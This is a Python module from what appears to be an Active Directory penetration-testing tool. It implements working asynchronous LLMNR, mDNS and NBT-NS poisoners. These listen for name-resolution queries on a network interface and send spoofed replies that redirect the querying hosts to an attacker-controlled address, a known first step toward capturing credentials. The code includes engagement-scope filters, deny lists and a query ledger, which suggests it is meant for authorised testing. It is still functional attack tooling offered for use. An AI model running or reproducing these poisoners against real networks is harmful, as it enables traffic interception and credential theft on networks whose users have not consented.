"""Async LLMNR / mDNS / NBT-NS poisoners.

Each poisoner binds the appropriate UDP socket via ``asysocks``'
``UniServer`` (which already handles multicast group registration on IPv4
and IPv6 for LLMNR/mDNS, and ``SO_BROADCAST`` for NBT-NS), reads inbound
datagrams from an ``asyncio.Queue``, parses the query, decides whether to
respond based on a per-host filter, and replies pointing at the configured
attacker IP.

Public surface
--------------
- ``PoisonerConfig`` — IP/interface + filtering knobs.
- ``PoisonObservation`` — emitted on every poisoned reply for telemetry.
- ``LLMNRPoisoner``, ``MDNSPoisoner``, ``NBTNSPoisoner`` — async start/stop.

The orchestrator (``PoisoningSuite``) lives in ``orchestrator.py`` and
composes the three.
"""

from __future__ import annotations

import asyncio
import contextlib
from collections.abc import Awaitable, Callable
from dataclasses import dataclass, field

from rich.markup import escape as escape_markup

from adscan_internal.rich_output import mark_sensitive, print_info_debug
from adscan_internal.services.poisoning import query_ledger as ql
from adscan_internal.services.poisoning.interface_scope import InterfaceScope
from adscan_internal.services.poisoning.packets import (
    build_llmnr_response,
    build_mdns_response,
    build_nbtns_response,
    parse_llmnr_query,
    parse_mdns_query,
    parse_nbtns_query,
)


# ---------------------------------------------------------------------------
# Public types
# ---------------------------------------------------------------------------

@dataclass(frozen=True)
class PoisonerConfig:
    """Configuration shared by all three poisoners.

    ``interface_name`` is required: ``asysocks`` uses it to look up the IPs
    bound to that interface for multicast group registration (LLMNR/mDNS) and
    broadcast bind (NBT-NS).  ``our_ipv4`` is the address advertised back to
    victims; if ``None`` it is auto-derived from the interface.
    """

    interface_name: str
    our_ipv4: str | None = None
    our_ipv6: str | None = None

    # Hostname filter — if set, only respond to names matching one of these
    # (case-insensitive substring match).  Empty set = respond to everything.
    name_allowlist: frozenset[str] = field(default_factory=frozenset)

    # Hosts we must never poison (e.g. DC IPs, our own IP).
    ip_denylist: frozenset[str] = field(default_factory=frozenset)

    ttl_seconds: int | None = None  # None = use protocol default


@dataclass(frozen=True)
class PoisonObservation:
    """Emitted to ``observation_callback`` after every poisoned reply."""

    protocol: str          # "llmnr" | "mdns" | "nbtns"
    victim_ip: str
    queried_name: str


PoisonCallback = Callable[[PoisonObservation], Awaitable[None]] | None


# ---------------------------------------------------------------------------
# Common helpers
# ---------------------------------------------------------------------------

def _interface_primary_ipv4(interface_name: str) -> str | None:
    """Return the first IPv4 address bound to ``interface_name`` (or ``None``)."""

    from adscan_core.pal import net as pal_net

    return pal_net.interface_ipv4_for(interface_name)


def _interface_ipv4_addresses(interface_name: str) -> list[str]:
    """Return every IPv4 address bound to ``interface_name`` (possibly empty)."""

    from adscan_core.pal import net as pal_net

    try:
        return list(pal_net.interface_ipv4_addresses_for(interface_name) or [])
    except Exception:  # noqa: BLE001 - an unreadable NIC answers with the primary
        return []


def _interface_ipv4_networks(interface_name: str) -> list[str]:
    """Return the IPv4 networks ``interface_name`` sits on (possibly empty)."""

    from adscan_core.pal import net as pal_net

    try:
        return list(pal_net.interface_ipv4_networks_for(interface_name) or [])
    except Exception:  # noqa: BLE001 - unreadable networks answer nothing
        return []


def _interface_index(interface_name: str) -> int | None:
    """Return the kernel index of ``interface_name`` (``None`` when not checkable)."""

    from adscan_core.pal import net as pal_net

    try:
        return pal_net.interface_index(interface_name)
    except Exception:  # noqa: BLE001 - no index, the source-network check stands alone
        return None


def _kernel_source_toward(victim_ip: str) -> str | None:
    """The source address the kernel would use toward ``victim_ip`` (or ``None``)."""

    from adscan_internal.services.listener_ip import (  # noqa: PLC0415
        kernel_source_ip_toward,
    )

    return kernel_source_ip_toward(victim_ip)


def _querying_host_in_scope(victim_ip: str) -> bool:
    """Whether the engagement scope lets this host be answered.

    Asks the session's asset scope (one attribute read when none is recorded;
    cached per address otherwise, and invalidated by every scope revision).
    Silent on purpose: this runs on the job thread for every datagram, and a
    job thread never prints. An address the engine cannot place is refused.
    """

    from adscan_internal.services.engagement_scope import (  # noqa: PLC0415
        host_scope_verdict,
    )

    return host_scope_verdict(None, host=victim_ip, connect_address=victim_ip).allowed


def _skip_reason(
    config: PoisonerConfig,
    *,
    our_ipv4: str | None,
    victim_ip: str,
    queried_name: str,
) -> str | None:
    """Why this query must NOT be answered, or ``None`` to answer it.

    Applies the allow/deny filters, the engagement scope first. Called for
    every datagram, so a scope change made while the job runs applies to the
    next query. A querying host the engagement scope excludes is never
    answered. The returned token is the decision the query ledger records.
    """

    if victim_ip in config.ip_denylist:
        return ql.SKIP_IP_DENYLIST
    if not _querying_host_in_scope(victim_ip):
        return ql.SKIP_OUT_OF_SCOPE
    if our_ipv4 and victim_ip == our_ipv4:
        # Don't poison our own probes.
        return ql.SKIP_OWN_PROBE
    if config.name_allowlist:
        lowered = queried_name.casefold()
        if not any(token.casefold() in lowered for token in config.name_allowlist):
            return ql.SKIP_NAME_FILTERED
    return None


def _should_respond(
    config: PoisonerConfig,
    *,
    our_ipv4: str | None,
    victim_ip: str,
    queried_name: str,
) -> bool:
    """Whether this query is answered (see :func:`_skip_reason`)."""

    return (
        _skip_reason(
            config, our_ipv4=our_ipv4, victim_ip=victim_ip, queried_name=queried_name
        )
        is None
    )


# ---------------------------------------------------------------------------
# Base
# ---------------------------------------------------------------------------

class _Poisoner:
    """Shared lifecycle: build asysocks UDPServer, read queue, dispatch."""

    protocol: str = ""
    bindtype: int = 0  # asysocks bindtype: 2=LLMNR, 3=NBTNS, 4=MDNS

    def __init__(
        self,
        config: PoisonerConfig,
        observation_callback: PoisonCallback = None,
    ) -> None:
        self._config = config
        self._observation_callback = observation_callback
        self._server = None
        self._task: asyncio.Task[None] | None = None
        self._stop_event = asyncio.Event()
        self._our_ipv4 = config.our_ipv4 or _interface_primary_ipv4(
            config.interface_name
        )
        self._our_ipv6 = config.our_ipv6
        self._interface_ipv4s = frozenset(
            _interface_ipv4_addresses(config.interface_name)
        ) | ({self._our_ipv4} if self._our_ipv4 else set())
        self._raw_socket = None  # set in start() after asysocks binds
        # Until the socket says the kernel reports arrival interfaces (start()),
        # only the source-network half of the interface scope can be checked.
        self._interface_scope = InterfaceScope.build(
            config.interface_name,
            ifindex=None,
            networks=_interface_ipv4_networks(config.interface_name),
        )
        self._ledger = ql.QueryLedger(self.protocol)

    def _advertise_ipv4_for(self, victim_ip: str) -> str | None:
        """Return the address to put in the poisoned answer for ``victim_ip``.

        An explicitly configured address (an operator declaration) always wins.
        Otherwise the victim gets the address of THIS interface that the kernel
        uses as the source toward it, which is the address on the victim's own
        subnet when the interface carries several. When that route leaves by
        another interface (a routed victim), the interface's primary address is
        the honest answer, as before.
        """

        if self._config.our_ipv4:
            return self._config.our_ipv4
        try:
            source = _kernel_source_toward(victim_ip)
        except Exception:  # noqa: BLE001 - inconclusive, answer with the primary
            source = None
        if source and source in self._interface_ipv4s:
            return source
        return self._our_ipv4

    def _is_own_address(self, ip: str) -> bool:
        """True for any address of this interface (never poison our own probes)."""

        return ip in self._interface_ipv4s

    async def start(self) -> None:
        """Bind the socket and start the dispatch loop."""

        from asysocks.unicomm.common.packetizers import Packetizer  # noqa: PLC0415
        from asysocks.unicomm.common.target import UniProto, UniTarget  # noqa: PLC0415
        from asysocks.unicomm.server import UniServer  # noqa: PLC0415

        # asysocks treats target.hostname as the interface NAME for multicast
        # registration / broadcast bind.  Port is ignored for LLMNR/mDNS
        # (hardcoded inside start_*_server) but required for NBT-NS (137).
        target = UniTarget(
            self._config.interface_name,
            self._listen_port(),
            UniProto.SERVER_UDP,
        )
        # The interface's addresses come from the PAL, so the server joins its
        # groups on a platform where the vendored lookup has no backend (Windows).
        self._server = UniServer(
            target,
            Packetizer(),
            bindtype=self.bindtype,
            interface_ips=_interface_ipv4_addresses(self._config.interface_name) or None,
        )
        ok, err = await self._server.start_udp_server()
        if not ok:
            raise RuntimeError(
                f"{self.protocol} poisoner failed to bind on "
                f"{self._config.interface_name}: {err}"
            )
        in_queue: asyncio.Queue = self._server.udpprotocol.in_queue
        socket_scope = dict(getattr(self._server, "udp_interface_scope", None) or {})
        self._interface_scope = InterfaceScope.build(
            self._config.interface_name,
            ifindex=(
                _interface_index(self._config.interface_name)
                if socket_scope.get("arrival_interface")
                else None
            ),
            networks=_interface_ipv4_networks(self._config.interface_name),
        )
        # asyncio.trsock.TransportSocket (Python ≥3.12) has no sendto().
        # Use the raw socket stored on udpsocket instead.
        self._raw_socket = self._server.udpsocket
        self._stop_event.clear()
        self._task = asyncio.create_task(self._dispatch_loop(in_queue))
        print_info_debug(
            f"poisoner {self.protocol}: listening on iface "
            f"{self._config.interface_name}, advertising "
            f"{mark_sensitive(self._our_ipv4 or '-', 'ip')}; "
            f"{self._interface_scope.describe()} (socket bound to the interface: "
            f"{'yes' if socket_scope.get('device_bound') else 'no'}, own multicast "
            f"groups only: {'yes' if socket_scope.get('own_groups_only') else 'no'}"
            + (
                f", receives the interface's broadcasts: "
                f"{'yes' if socket_scope.get('receives_broadcast') else 'no'}"
                if "receives_broadcast" in socket_scope
                else ""
            )
            + ")"
        )

    async def stop(self) -> None:
        """Stop the dispatch loop and tear down the socket."""

        self._stop_event.set()
        if self._task is not None:
            self._task.cancel()
            with contextlib.suppress(asyncio.CancelledError, Exception):
                await self._task
            self._task = None
        if self._server is not None:
            transport = self._server.udptransport
            if transport is not None:
                with contextlib.suppress(Exception):
                    transport.close()
            self._server = None
        self._ledger.summarize(final=True)

    # -- subclass hooks ----------------------------------------------------

    def _listen_port(self) -> int:
        raise NotImplementedError

    def _parse(self, data: bytes):  # noqa: ANN202 - protocol-specific query type
        raise NotImplementedError

    def _build_reply(self, query, our_ipv4: str | None) -> bytes | None:  # noqa: ANN001
        raise NotImplementedError

    def _requires_ipv4(self) -> bool:
        return False

    async def _handle_datagram(
        self,
        sock,  # noqa: ANN001, ARG002
        data: bytes,
        addr: tuple[str, int],
        arrival_ifindex: int | None = None,
    ) -> None:
        """Parse, decide, answer, and record the decision in the query ledger.

        The interface scope comes first: a datagram that arrived on another
        interface, or from an address outside this interface's networks, is
        discarded before it is read as a query, and only counted.
        """

        victim_ip = addr[0].replace("::ffff:", "")
        refusal = self._interface_scope.refusal(victim_ip, arrival_ifindex=arrival_ifindex)
        if refusal is not None:
            self._ledger.record_out_of_interface_scope(source_ip=victim_ip, reason=refusal)
            return
        query = self._parse(data)
        if query is None:
            self._ledger.record(
                querier_ip=victim_ip, queried_name="", decision=ql.SKIP_UNPARSED
            )
            return
        name = query.name
        if self._is_own_address(victim_ip):
            self._ledger.record(
                querier_ip=victim_ip, queried_name=name, decision=ql.SKIP_OWN_ADDRESS
            )
            return
        our_ipv4 = self._advertise_ipv4_for(victim_ip)
        reason = _skip_reason(
            self._config, our_ipv4=our_ipv4, victim_ip=victim_ip, queried_name=name
        )
        if reason is None and self._requires_ipv4() and our_ipv4 is None:
            reason = ql.SKIP_NO_IPV4
        if reason is not None:
            self._ledger.record(querier_ip=victim_ip, queried_name=name, decision=reason)
            return
        reply = self._build_reply(query, our_ipv4)
        if reply is None:
            self._ledger.record(
                querier_ip=victim_ip, queried_name=name, decision=ql.SKIP_NO_REPLY
            )
            return
        if self._raw_socket is None:
            self._ledger.record(
                querier_ip=victim_ip, queried_name=name, decision=ql.SKIP_NO_SOCKET
            )
            return
        self._raw_socket.sendto(reply, addr)
        self._ledger.record(querier_ip=victim_ip, queried_name=name, decision=ql.ANSWERED)
        await self._emit(PoisonObservation(self.protocol, victim_ip, name))

    # -- main loop ---------------------------------------------------------

    async def _dispatch_loop(self, in_queue: asyncio.Queue) -> None:
        while not self._stop_event.is_set():
            try:
                item = await asyncio.wait_for(in_queue.get(), timeout=0.5)
            except asyncio.TimeoutError:
                continue
            if not isinstance(item, tuple) or len(item) not in (3, 4):
                # connection_lost path: (None, exc) — exit cleanly.
                return
            # A fourth element is the arrival interface the kernel reported.
            sock, data, addr = item[:3]
            arrival_ifindex = item[3] if len(item) == 4 else None
            try:
                await self._handle_datagram(sock, data, addr, arrival_ifindex)
            except Exception as exc:  # noqa: BLE001
                print_info_debug(
                    f"poisoner {self.protocol}: handler error from "
                    f"{mark_sensitive(str(addr[0] if addr else '-'), 'ip')}: "
                    f"{escape_markup(str(exc))}"
                )

    async def _emit(self, observation: PoisonObservation) -> None:
        if self._observation_callback is not None:
            with contextlib.suppress(Exception):
                await self._observation_callback(observation)


# ---------------------------------------------------------------------------
# LLMNR — UDP 5355
# ---------------------------------------------------------------------------

class LLMNRPoisoner(_Poisoner):
    protocol = "llmnr"
    bindtype = 2

    def _listen_port(self) -> int:
        return 5355

    def _parse(self, data: bytes):  # noqa: ANN202
        return parse_llmnr_query(data)

    def _build_reply(self, query, our_ipv4: str | None) -> bytes | None:  # noqa: ANN001
        ttl = self._config.ttl_seconds if self._config.ttl_seconds is not None else 30
        return build_llmnr_response(
            query,
            our_ipv4=our_ipv4,
            our_ipv6=self._our_ipv6,
            ttl_seconds=ttl,
        )


# ---------------------------------------------------------------------------
# mDNS — UDP 5353
# ---------------------------------------------------------------------------

class MDNSPoisoner(_Poisoner):
    protocol = "mdns"
    bindtype = 4

    def _listen_port(self) -> int:
        return 5353

    def _parse(self, data: bytes):  # noqa: ANN202
        return parse_mdns_query(data)

    def _build_reply(self, query, our_ipv4: str | None) -> bytes | None:  # noqa: ANN001
        ttl = self._config.ttl_seconds if self._config.ttl_seconds is not None else 120
        return build_mdns_response(
            query,
            our_ipv4=our_ipv4,
            our_ipv6=self._our_ipv6,
            ttl_seconds=ttl,
        )


# ---------------------------------------------------------------------------
# NBT-NS — UDP 137
# ---------------------------------------------------------------------------

class NBTNSPoisoner(_Poisoner):
    protocol = "nbtns"
    bindtype = 3

    def _listen_port(self) -> int:
        return 137

    def _requires_ipv4(self) -> bool:
        return True  # NBT-NS is IPv4-only — can't respond without an IPv4.

    def _parse(self, data: bytes):  # noqa: ANN202
        return parse_nbtns_query(data)

    def _build_reply(self, query, our_ipv4: str | None) -> bytes | None:  # noqa: ANN001
        ttl = (
            self._config.ttl_seconds if self._config.ttl_seconds is not None else 165
        )
        return build_nbtns_response(query, our_ipv4=our_ipv4, ttl_seconds=ttl)


__all__ = [
    "LLMNRPoisoner",
    "MDNSPoisoner",
    "NBTNSPoisoner",
    "PoisonObservation",
    "PoisonerConfig",
]
